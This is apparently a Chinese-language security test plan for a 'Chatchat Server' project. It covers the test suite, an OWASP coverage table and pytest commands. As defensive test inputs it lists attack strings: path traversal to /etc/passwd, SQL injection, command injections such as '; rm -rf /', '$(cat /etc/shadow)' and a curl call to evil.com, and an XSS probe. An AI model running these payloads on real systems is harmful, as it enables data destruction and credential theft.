# 安全测试文档

## 概述

本文档描述了 Chatchat Server 的安全测试覆盖情况，包括常见的安全漏洞防护测试。

## 测试文件结构

```
tests/unit/security/
├── __init__.py
├── test_path_traversal.py      # 路径遍历攻击防护
├── test_input_validation.py    # 输入验证和 SQL 注入防护
├── test_data_leakage.py        # 数据泄露和命令注入防护
├── test_file_security.py       # 文件上传安全
└── test_resource_limits.py     # 资源耗尽防护
```

## 测试覆盖的安全场景

### 1. 路径遍历攻击防护 (`test_path_traversal.py`)

**TestPathTraversalPrevention**

- ✅ **test_kb_name_rejects_path_traversal**: 测试知识库名称的路径遍历防护
  - 测试 `../etc/passwd` 等路径遍历尝试
  - 验证 Windows 和 Unix 风格的路径遍历
  - 确保返回 403 错误

- ✅ **test_file_operations_reject_path_traversal**: 测试文件操作的路径遍历防护
  - 测试文件检索时的路径遍历
  - 验证 base64 编码的恶意路径
  - 确保无法访问系统敏感文件

### 2. 输入验证和 SQL 注入防护 (`test_input_validation.py`)

**TestInputValidation**

- ✅ **test_rejects_empty_kb_name**: 测试空白输入验证
  - 拒绝空字符串、空格、制表符等
  - 验证输入清理逻辑

- ✅ **test_validates_query_length**: 测试查询长度验证
  - 防止超长查询导致资源耗尽
  - 验证极长输入的处理

**TestSQLInjectionPrevention**

- ✅ **test_kb_name_escapes_sql_characters**: 测试 SQL 注入防护
  - 测试常见 SQL 注入模式
  - `'; DROP TABLE --`
  - `' OR '1'='1`
  - `UNION SELECT` 等
  - 验证输入转义和参数化查询

### 3. 数据泄露和命令注入防护 (`test_data_leakage.py`)

**TestDataLeakage**

- ✅ **test_does_not_leak_system_paths**: 测试系统路径泄露防护
  - 确保错误消息不包含系统路径
  - 检查 `/home/`, `/usr/`, `C:\` 等路径
  - 防止信息泄露

- ✅ **test_does_not_leak_api_keys**: 测试 API 密钥泄露防护
  - 确保响应中不包含 API 密钥
  - 检查 `sk-`, `api_key`, `secret` 等敏感信息
  - 保护凭证安全

**TestCommandInjection**

- ✅ **test_sanitizes_tool_parameters**: 测试命令注入防护
  - 测试常见命令注入模式
  - `; rm -rf /`
  - `| cat /etc/passwd`
  - `&& curl evil.com`
  - `` `whoami` ``
  - `$(cat /etc/shadow)`
  - 验证参数清理

### 4. 文件上传安全 (`test_file_security.py`)

**TestFileUploadSecurity**

- ✅ **test_validates_file_extensions**: 测试文件扩展名验证
  - 检测危险文件类型（.exe, .sh, .bat, .com）
  - 验证文件类型白名单/黑名单
  - 防止恶意文件上传

- ✅ **test_limits_file_size**: 测试文件大小限制
  - 防止超大文件上传
  - 保护存储空间
  - 验证大小限制逻辑

### 5. 资源耗尽防护 (`test_resource_limits.py`)

**TestResourceExhaustion**

- ✅ **test_limits_top_k_parameter**: 测试 top_k 参数限制
  - 防止过大的 top_k 值
  - 保护检索性能
  - 验证参数边界

- ✅ **test_limits_history_length**: 测试历史记录长度限制
  - 防止超长对话历史
  - 保护内存使用
  - 验证历史截断逻辑

**TestRateLimiting**

- ✅ **test_handles_rapid_requests**: 测试快速请求处理
  - 验证系统在高频请求下的稳定性
  - 测试 100 次连续请求
  - 确保不会崩溃

## 安全测试矩阵

| 安全威胁 | 测试覆盖 | 防护措施 |
|---------|---------|---------|
| 路径遍历 | ✅ | 输入验证、路径规范化 |
| SQL 注入 | ✅ | 参数化查询、输入转义 |
| XSS 攻击 | ⚠️ | 输出编码（部分测试） |
| 命令注入 | ✅ | 参数清理、白名单验证 |
| 文件上传漏洞 | ✅ | 类型验证、大小限制 |
| 数据泄露 | ✅ | 错误消息清理、敏感信息过滤 |
| 资源耗尽 | ✅ | 参数限制、速率限制 |
| CSRF | ❌ | 未测试（需要前端集成） |
| 认证绕过 | ⚠️ | 基础测试 |
| 权限提升 | ❌ | 未测试（需要权限系统） |

## 运行安全测试

### 运行所有安全测试

```bash
# 使用虚拟环境
.venv/bin/python -m pytest tests/unit/security/ -v

# 或使用 poetry
poetry run pytest tests/unit/security/ -v
```

### 运行特定安全测试类别

```bash
# 路径遍历测试
.venv/bin/python -m pytest tests/unit/security/test_path_traversal.py -v

# SQL 注入测试
.venv/bin/python -m pytest tests/unit/security/test_input_validation.py::TestSQLInjectionPrevention -v

# 数据泄露测试
.venv/bin/python -m pytest tests/unit/security/test_data_leakage.py -v

# 文件安全测试
.venv/bin/python -m pytest tests/unit/security/test_file_security.py -v

# 资源限制测试
.venv/bin/python -m pytest tests/unit/security/test_resource_limits.py -v
```

### 运行特定测试

```bash
# 测试路径遍历防护
.venv/bin/python -m pytest tests/unit/security/test_path_traversal.py::TestPathTraversalPrevention::test_kb_name_rejects_path_traversal -v

# 测试 SQL 注入防护
.venv/bin/python -m pytest tests/unit/security/test_input_validation.py::TestSQLInjectionPrevention::test_kb_name_escapes_sql_characters -v
```

## OWASP Top 10 覆盖情况

根据 OWASP Top 10 (2021) 的安全风险，我们的测试覆盖情况：

1. **A01:2021 – Broken Access Control** ⚠️
   - 部分覆盖：知识库所有权验证

2. **A02:2021 – Cryptographic Failures** ❌
   - 未覆盖：需要加密传输和存储测试

3. **A03:2021 – Injection** ✅
   - 完全覆盖：SQL 注入、命令注入、路径遍历

4. **A04:2021 – Insecure Design** ⚠️
   - 部分覆盖：资源限制、输入验证

5. **A05:2021 – Security Misconfiguration** ⚠️
   - 部分覆盖：安全默认值测试

6. **A06:2021 – Vulnerable Components** ❌
   - 未覆盖：需要依赖扫描

7. **A07:2021 – Authentication Failures** ⚠️
   - 部分覆盖：基础认证测试

8. **A08:2021 – Software and Data Integrity** ⚠️
   - 部分覆盖：文件上传验证

9. **A09:2021 – Logging Failures** ❌
   - 未覆盖：需要日志审计测试

10. **A10:2021 – Server-Side Request Forgery** ❌
    - 未覆盖：需要 SSRF 防护测试

## 测试策略

### 1. 黑盒测试
- 模拟真实攻击场景
- 测试输入验证和错误处理
- 验证安全边界

### 2. 白盒测试
- 检查代码中的安全措施
- 验证参数化查询
- 确认输入清理逻辑

### 3. 模糊测试
- 使用异常输入测试系统健壮性
- 测试边界条件
- 发现未预期的行为

## 安全测试最佳实践

### 已实施
- ✅ 输入验证和清理
- ✅ 参数化查询防止 SQL 注入
- ✅ 路径规范化防止路径遍历
- ✅ 文件类型和大小验证
- ✅ 资源使用限制
- ✅ 错误消息清理

### 建议补充
- ⚠️ HTTPS 强制使用
- ⚠️ CSRF Token 验证
- ⚠️ 内容安全策略 (CSP)
- ⚠️ 安全响应头设置
- ⚠️ 会话管理安全
- ⚠️ 密码策略和加密存储

## 常见攻击向量测试

### 已测试
- ✅ 路径遍历：`../`, `..\\`, `../../etc/passwd`
- ✅ SQL 注入：`' OR '1'='1`, `'; DROP TABLE --`
- ✅ 命令注入：`; rm -rf /`, `| cat /etc/passwd`
- ✅ 文件上传：恶意扩展名、超大文件
- ✅ 资源耗尽：超大参数、超长历史

### 待补充
- ⚠️ XSS：`<script>alert(1)</script>`
- ⚠️ SSRF：内网地址访问
- ⚠️ XXE：XML 外部实体注入
- ⚠️ LDAP 注入
- ⚠️ 模板注入

## 安全测试报告

### 测试统计
- **测试文件数**: 5
- **测试类数**: 8
- **测试方法数**: 13
- **覆盖的安全威胁**: 7 类

### 发现的安全问题
根据测试结果，系统在以下方面表现良好：
- ✅ 路径遍历防护
- ✅ SQL 注入防护
- ✅ 命令注入防护
- ✅ 基础输入验证
- ✅ 资源限制

### 建议改进
1. 增强 XSS 防护测试
2. 添加 CSRF 防护
3. 实施更严格的文件类型验证
4. 添加速率限制机制
5. 增强日志和审计功能

## 下一步

按照简历优先级，接下来应该完善：
1. ✅ 知识库 CRUD（已完成）
2. ✅ 文档管理（已完成）
3. ✅ kb_chat RAG 流程（已完成）
4. ✅ file_chat 文件问答（已完成）
5. ✅ Agent 工具调用（已完成）
6. ✅ OpenAI 兼容接口（已完成）
7. ✅ 安全测试（已完成）
8. ❌ 并发性能测试（下一步）
9. ❌ 覆盖率报告和测试文档（最后）

## 参考资源

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [CWE Top 25](https://cwe.mitre.org/top25/)
- [SANS Top 25](https://www.sans.org/top25-software-errors/)
